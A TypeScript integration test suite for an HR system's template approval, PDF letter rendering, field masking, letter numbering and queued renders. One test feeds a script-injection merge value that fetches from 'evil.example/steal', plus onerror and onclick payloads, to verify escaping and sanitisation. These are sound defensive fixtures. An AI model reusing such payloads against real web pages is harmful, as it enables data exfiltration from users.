import { randomUUID } from 'node:crypto';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { eq } from '@solarhr/db/orm';
import {
  documentRenderRequests,
  documentTemplateVersions,
  documentVersions,
  generatedDocuments,
  legalEntities,
  numberSequences,
  roleAssignments,
  type Database,
} from '@solarhr/db';
import { createSeededTestDatabase, databaseTestGate, type SeededTestDatabase } from '../testing';
import { createTestObjectStore, type TestObjectStore } from '../storage/testing';
import { withScope } from '../access/scope';
import { approveRequest } from '../approvals/engine';
import { AccessDeniedError, ConflictError, NotFoundError } from '../errors';
import { registerDocumentOwner } from '../documents/owners';
import { readDocument, type DocumentDeps } from '../documents/service';
import {
  createChromiumPdfRenderer,
  RemoteResourceError,
  type ChromiumPdfRenderer,
} from '../pdf/chromium';
import { inspectPdf } from '../pdf/test-utils';
import { TINY_PNG } from '../documents/test-files';
import type { TemplateError } from './fields';
import { generateDocument, type GenerateInput } from './generate';
import { hashMergeData } from './merge';
import { getRenderStatus, processRenderRequest, queueRender, runRenderSweep } from './render-queue';
import { createTemplate, getPublishedVersion, saveDraft, submitVersionForPublish } from './service';
import { buildDocumentHtml } from './layout';

const gate = await databaseTestGate();

const errorOf = (promise: Promise<unknown>) =>
  promise.then(
    () => undefined,
    (error: unknown) => error,
  );

describe.skipIf(!gate.available)(
  'templates and PDF generation (database + headless Chromium)',
  () => {
    let t: SeededTestDatabase;
    let db: Database;
    let storage: TestObjectStore;
    let renderer: ChromiumPdfRenderer;
    let deps: DocumentDeps & { renderer: ChromiumPdfRenderer };
    const clock = new Date('2026-11-19T06:00:00Z');

    const as = async <R>(key: string, work: Parameters<typeof withScope<R>>[2]) =>
      withScope(db, await t.actor(key), work);

    const offer = (overrides: Record<string, string | number | bigint> = {}): GenerateInput => ({
      templateKey: 'offer_letter',
      legalEntityId: t.id('entity:DHE'),
      ownerEntityType: 'recruitment.offer',
      ownerEntityId: randomUUID(),
      subjectUserId: t.userId('candidate'),
      issueDate: '2026-11-19',
      revealSensitive: true,
      data: {
        candidateName: 'Isha Demo-Kapoor',
        designation: 'Project Engineer',
        department: 'Projects',
        reportingTo: 'Farhan Demo-Sheikh',
        workLocation: 'Pune head office',
        joiningDate: '2027-01-04',
        annualCtc: 120000000n,
        probationMonths: 6,
        acceptBy: '2026-12-01',
        signatoryName: 'Kavita Demo-Rao',
        signatoryTitle: 'HR Administrator',
        ...overrides,
      },
    });

    beforeAll(async () => {
      t = await createSeededTestDatabase();
      // Offers belong to a candidate in the head-office entity; the owner registry supplies the scope.
      registerDocumentOwner('recruitment.offer', async () => ({
        legalEntityId: t.id('entity:DHE'),
        departmentId: null,
        subjectUserId: t.userId('candidate'),
      }));
      db = t.client.db;
      storage = await createTestObjectStore();
      renderer = createChromiumPdfRenderer();
      deps = { store: storage.store, now: () => clock, renderer };
      // The entity's logo lives in object storage; the letterhead is drawn from the entity record.
      await storage.store.put('entities/dhe/logo.png', TINY_PNG, { contentType: 'image/png' });
      await db
        .update(legalEntities)
        .set({ logoFileKey: 'entities/dhe/logo.png' })
        .where(eq(legalEntities.id, t.id('entity:DHE')));
    });
    afterAll(async () => {
      await renderer?.close();
      await storage?.cleanup();
      await t?.drop();
    });

    it('publishes the seeded offer letter through approval; the maker cannot approve', async () => {
      const versionId = t.id('template:offer_letter:v1');
      // Not usable while it is only a draft.
      expect(
        await errorOf(as('hrexec', async (s) => getPublishedVersion(s, 'offer_letter'))),
      ).toBeInstanceOf(NotFoundError);
      expect(
        await errorOf(as('hrexec', async (s) => generateDocument(s, offer(), deps))),
      ).toBeInstanceOf(NotFoundError);

      // The maker would be an eligible approver by role: they still cannot decide on their own record.
      await db.insert(roleAssignments).values({
        orgId: t.orgId,
        userId: t.userId('hrexec'),
        roleId: t.id('role:hr_admin'),
        scopeType: 'all',
        effectiveFrom: '2024-04-01',
      });
      // Only people with the template permission can submit.
      expect(
        await errorOf(as('employee', async (s) => submitVersionForPublish(s, versionId))),
      ).toBeDefined();
      const { requestId } = await as('hrexec', async (s) => submitVersionForPublish(s, versionId));
      const [pending] = await db
        .select()
        .from(documentTemplateVersions)
        .where(eq(documentTemplateVersions.id, versionId));
      expect(pending!.status).toBe('pending_approval');

      const refused = await errorOf(
        as('hrexec', async (s) => approveRequest(s, requestId, { comment: 'self' })),
      );
      expect(refused).toBeInstanceOf(AccessDeniedError);
      expect((refused as AccessDeniedError).code).toBe('errors.approvals.makerChecker');
      // Frozen while pending.
      expect(
        await errorOf(
          as('hrexec', async (s) => saveDraft(s, versionId, { bodyHtml: '<p>x</p>', fields: [] })),
        ),
      ).toBeInstanceOf(ConflictError);
      await expect(
        db
          .update(documentTemplateVersions)
          .set({ bodyHtml: '<p>changed</p>' })
          .where(eq(documentTemplateVersions.id, versionId)),
      ).rejects.toThrow();

      await as('hradmin', async (s) => approveRequest(s, requestId, { comment: 'Reviewed' }));
      const [published] = await db
        .select()
        .from(documentTemplateVersions)
        .where(eq(documentTemplateVersions.id, versionId));
      expect(published!.status).toBe('published');
      expect(published!.publishedBy).toBe(t.userId('hradmin'));
      await expect(
        db
          .update(documentTemplateVersions)
          .set({ bodyHtml: '<p>changed</p>' })
          .where(eq(documentTemplateVersions.id, versionId)),
      ).rejects.toThrow();
      await expect(
        db.delete(documentTemplateVersions).where(eq(documentTemplateVersions.id, versionId)),
      ).rejects.toThrow();
    });

    it('submits a template whose name contains a long number without being refused', async () => {
      const { version } = await as('hrexec', async (s) =>
        createTemplate(s, {
          key: 'numbered_notice',
          kind: 'letter',
          name: 'Notice 123456789012',
          bodyHtml: '<p>Hello {{name}}</p>',
          fields: [{ key: 'name', label: 'Name', type: 'text', required: true, sensitive: false }],
        }),
      );
      const { requestId } = await as('hrexec', async (s) => submitVersionForPublish(s, version.id));
      expect(requestId).toBeTruthy();
    });

    it('renders an A4 PDF with letterhead, logo, letter number and merged fields', async () => {
      const input = offer();
      const result = await as('hrexec', async (s) => generateDocument(s, input, deps));
      expect(result.letterNumber).toBe('OFR/DHE/26-27/0001');

      const { bytes, version } = await as('hrexec', async (s) =>
        readDocument(s, result.documentId, {}, deps),
      );
      expect(version.source).toBe('generated');
      expect(version.mediaType).toBe('application/pdf');
      const pdf = await inspectPdf(bytes);
      expect(pdf.pages).toBe(1);
      expect(Math.abs(pdf.firstPageSize.width - 595.28)).toBeLessThan(1.5);
      expect(Math.abs(pdf.firstPageSize.height - 841.89)).toBeLessThan(1.5);
      expect(pdf.images).toBeGreaterThanOrEqual(1); // the logo
      for (const expected of [
        'Offer of employment: Project Engineer',
        'Dear Isha Demo-Kapoor',
        'Demo Helios',
        'OFR/DHE/26-27/0001',
        '19 Nov 2026',
        '4 January 2027',
        '₹12,00,000.00',
        'Page 1 of 1',
      ]) {
        // Glyph spacing in extracted text varies; compare without whitespace.
        expect(pdf.text.replace(/\s+/g, '')).toContain(expected.replace(/\s+/g, ''));
      }

      // The record names the exact template version and a keyed hash of the data.
      const [record] = await db
        .select()
        .from(generatedDocuments)
        .where(eq(generatedDocuments.documentId, result.documentId));
      expect(record!.templateVersionId).toBe(t.id('template:offer_letter:v1'));
      expect(record!.mergeDataHash).toBe(hashMergeData(input.data));
      expect(record!.mergeDataHash).toMatch(/^[0-9a-f]{64}$/);
      expect(record!.letterNumber).toBe('OFR/DHE/26-27/0001');
    });

    it('masks sensitive fields unless the caller may reveal them, and numbers letters in sequence', async () => {
      // hrexec asks for reveal and has the permission: printed. Without the flag: masked.
      const masked = await as('hrexec', async (s) =>
        generateDocument(s, { ...offer(), revealSensitive: false }, deps),
      );
      const text = (
        await inspectPdf(
          (await as('hrexec', async (s) => readDocument(s, masked.documentId, {}, deps))).bytes,
        )
      ).text;
      expect(masked.letterNumber).toBe('OFR/DHE/26-27/0002');
      expect(text).toMatch(/₹\s?XXXXXX/);
      expect(text).not.toContain('12,00,000');

      // A caller without the reveal permission cannot unmask by asking.
      const actor = await t.actor('hrexec');
      const limited = {
        ...actor,
        grants: actor.grants.filter((g) => g.permission !== 'templates.field.reveal'),
      };
      const unmasked = await withScope(db, limited, async (s) =>
        generateDocument(s, offer(), deps),
      );
      const body = (
        await inspectPdf(
          (await as('hrexec', async (s) => readDocument(s, unmasked.documentId, {}, deps))).bytes,
        )
      ).text;
      expect(body).not.toContain('12,00,000');
      expect(unmasked.letterNumber).toBe('OFR/DHE/26-27/0003');
    });

    it('rejects undeclared, missing and extra fields, and neutralises script in merge values', async () => {
      const code = async (input: GenerateInput) =>
        (
          (await errorOf(as('hrexec', async (s) => generateDocument(s, input, deps)))) as
            TemplateError | undefined
        )?.code;
      const base = offer();
      expect(await code({ ...base, data: { ...base.data, ghost: 'x' } })).toBe(
        'errors.templates.extraField',
      );
      const { annualCtc: _omit, ...without } = base.data;
      void _omit;
      expect(await code({ ...base, data: without })).toBe('errors.templates.missingField');
      expect(await code({ ...base, data: { ...base.data, probationMonths: 'six' } })).toBe(
        'errors.templates.invalidField',
      );
      // A failed render takes no letter number: the next one is consecutive.
      const before = await db.select().from(numberSequences);
      const last = before.find((row) => row.kind === 'offer')!.lastValue;

      const hostile =
        '<script>fetch("http://evil.example/steal")</script><img src="http://evil.example/p.gif" onerror="alert(1)">{{annualCtc}}';
      const result = await as('hrexec', async (s) =>
        generateDocument(
          s,
          offer({ candidateName: hostile, designation: '{{@entityName}}' }),
          deps,
        ),
      );
      const text = (
        await inspectPdf(
          (await as('hrexec', async (s) => readDocument(s, result.documentId, {}, deps))).bytes,
        )
      ).text;
      // Shown as literal text: nothing ran, nothing was fetched, nothing was substituted.
      expect(text).toContain('<script>fetch("http://evil.example/steal")</script>');
      expect(text).toContain('onerror="alert(1)"');
      expect(text).toContain('{{annualCtc}}');
      expect(text).toContain('{{@entityName}}');
      const [after] = await db
        .select()
        .from(numberSequences)
        .where(eq(numberSequences.kind, 'offer'));
      expect(after!.lastValue).toBe(last + 1n);
    });

    it('never fetches remote resources while rendering', async () => {
      // Without the CSP of the layout, the request interception is the safeguard.
      const bare =
        '<!doctype html><html><body><p>x</p><img src="http://127.0.0.1:9/never.png"></body></html>';
      expect(await errorOf(renderer.render({ html: bare }))).toBeInstanceOf(RemoteResourceError);
      // With the layout, the CSP stops the request before it is made and rendering still works.
      const html = buildDocumentHtml({
        title: 't',
        bodyHtml: '<p>x</p>',
        entity: { legalName: 'Demo', addressLines: [] },
        fontCss: renderer.fontCss,
      });
      expect((await renderer.render({ html })).subarray(0, 5).toString()).toBe('%PDF-');
    });

    it('queues renders for the worker with the data encrypted at rest', async () => {
      const input = offer({ candidateName: 'Queued Demo-Person' });
      const { requestId } = await as('hrexec', async (s) => queueRender(s, input, clock));
      const [queued] = await db
        .select()
        .from(documentRenderRequests)
        .where(eq(documentRenderRequests.id, requestId));
      expect(queued!.status).toBe('queued');
      expect(queued!.dataEnc).toBeTruthy();
      expect(queued!.dataEnc).not.toContain('Queued Demo-Person');
      // Only the requester sees the status.
      expect(
        await errorOf(as('hradmin', async (s) => getRenderStatus(s, requestId))),
      ).toBeInstanceOf(NotFoundError);
      // Without the permission nothing is queued.
      expect(
        await errorOf(as('employee', async (s) => queueRender(s, input, clock))),
      ).toBeInstanceOf(AccessDeniedError);

      expect(await runRenderSweep(db, deps)).toEqual({ done: 1, failed: 0 });
      expect(await processRenderRequest(db, requestId, deps)).toBe('skipped');
      const status = await as('hrexec', async (s) => getRenderStatus(s, requestId));
      expect(status.status).toBe('done');
      expect(status.documentId).toBeTruthy();
      const [finished] = await db
        .select()
        .from(documentRenderRequests)
        .where(eq(documentRenderRequests.id, requestId));
      expect(finished!.dataEnc).toBeNull();
      const text = (
        await inspectPdf(
          (await as('hrexec', async (s) => readDocument(s, status.documentId!, {}, deps))).bytes,
        )
      ).text;
      expect(text).toContain('Queued Demo-Person');
      const versions = await db
        .select()
        .from(documentVersions)
        .where(eq(documentVersions.documentId, status.documentId!));
      expect(versions).toHaveLength(1);
    });

    it('generates the plain HR letter that was seeded as published', async () => {
      const result = await as('hradmin', async (s) =>
        generateDocument(
          s,
          {
            templateKey: 'hr_letter',
            legalEntityId: t.id('entity:DHE'),
            ownerEntityType: 'people.employee',
            ownerEntityId: randomUUID(),
            subjectUserId: t.userId('employee'),
            issueDate: '2026-11-19',
            data: {
              recipientName: 'Sameer Demo-Patil',
              subjectLine: 'Confirmation of employment',
              letterBody:
                'This is to confirm that you are employed with us.\nThis letter is issued on request.',
              signatoryName: 'Kavita Demo-Rao',
              signatoryTitle: 'HR Administrator',
            },
          },
          deps,
        ),
      );
      expect(result.letterNumber).toBe('HRL/DHE/26-27/0001');
      const pdf = await inspectPdf(
        (await as('hradmin', async (s) => readDocument(s, result.documentId, {}, deps))).bytes,
      );
      expect(pdf.text).toContain('Confirmation of employment');
      expect(pdf.text).toContain('This letter is issued on request.');
    });

    it('prints a frozen body through the same checks and escaping, never from a draft', async () => {
      const versionId = t.id('template:offer_letter:v1');
      const [published] = await db
        .select()
        .from(documentTemplateVersions)
        .where(eq(documentTemplateVersions.id, versionId));
      const failure = async (content: NonNullable<GenerateInput['content']>) => {
        const error = await errorOf(
          as('hrexec', async (s) => generateDocument(s, { ...offer(), content }, deps)),
        );
        return (error as TemplateError | undefined)?.code;
      };
      const body = published!.bodyHtml;
      const reworded = (extra: string) => ({
        templateVersionId: versionId,
        bodyHtml: body + extra,
      });
      expect(await failure(reworded('<script>alert(1)</script>'))).toBe(
        'errors.templates.tagNotAllowed',
      );
      expect(await failure(reworded('<p onclick="x()">hi</p>'))).toBe(
        'errors.templates.attributeNotAllowed',
      );
      expect(await failure(reworded('<p>{{ghost}}</p>'))).toBe('errors.templates.undeclaredField');
      expect(await failure({ templateVersionId: versionId, bodyHtml: '<p>Short.</p>' })).toBe(
        'errors.templates.unusedField',
      );
      // Another template's version, and a version that was never published, are refused.
      expect(await failure({ templateVersionId: t.id('template:hr_letter:v1') })).toBe(
        'errors.templates.notPublished',
      );
      const { version: draft } = await as('hrexec', async (s) =>
        createTemplate(s, {
          key: 'frozen_draft',
          kind: 'letter',
          name: 'Never published',
          bodyHtml: '<p>Hello {{name}}</p>',
          fields: [{ key: 'name', label: 'Name', type: 'text', required: true, sensitive: false }],
        }),
      );
      const notPrintable = await errorOf(
        as('hrexec', async (s) =>
          generateDocument(
            s,
            {
              ...offer(),
              templateKey: 'frozen_draft',
              data: { name: 'Isha' },
              content: { templateVersionId: draft.id },
            },
            deps,
          ),
        ),
      );
      expect((notPrintable as TemplateError).code).toBe('errors.templates.notPublished');

      const result = await as('hrexec', async (s) =>
        generateDocument(s, { ...offer(), content: reworded('<p>See you in January.</p>') }, deps),
      );
      expect(result.templateVersionId).toBe(versionId);
      const pdf = await inspectPdf(
        (await as('hrexec', async (s) => readDocument(s, result.documentId, {}, deps))).bytes,
      );
      expect(pdf.text).toContain('See you in January.');

      // Printing it again repeats its number and date; a caller cannot write in others.
      const content = { templateVersionId: versionId, as: result.printedAs };
      const reprint = (printed: typeof result.printedAs, documentId = result.documentId) =>
        errorOf(
          as('hrexec', async (s) =>
            generateDocument(
              s,
              {
                ...offer(),
                issueDate: '2030-01-01',
                documentId,
                content: { ...content, as: printed },
              },
              deps,
            ),
          ),
        );
      for (const forged of [
        { ...result.printedAs, letterNumber: 'OFR/DHE/26-27/9999' },
        { ...result.printedAs, issueDate: '2025-01-01' },
        { ...result.printedAs, documentId: randomUUID() },
      ]) {
        const refused = await reprint(forged, forged.documentId);
        expect((refused as TemplateError).code).toBe('errors.templates.notThatDocument');
      }
      // Another document cannot borrow them.
      const elsewhere = await reprint(result.printedAs, randomUUID());
      expect((elsewhere as TemplateError).code).toBe('errors.templates.notThatDocument');
      const again = await as('hrexec', async (s) =>
        generateDocument(s, { ...offer(), documentId: result.documentId, content }, deps),
      );
      expect(again.letterNumber).toBe(result.letterNumber);
      expect(again.printedAs.issueDate).toBe(result.printedAs.issueDate);
    });
  },
);
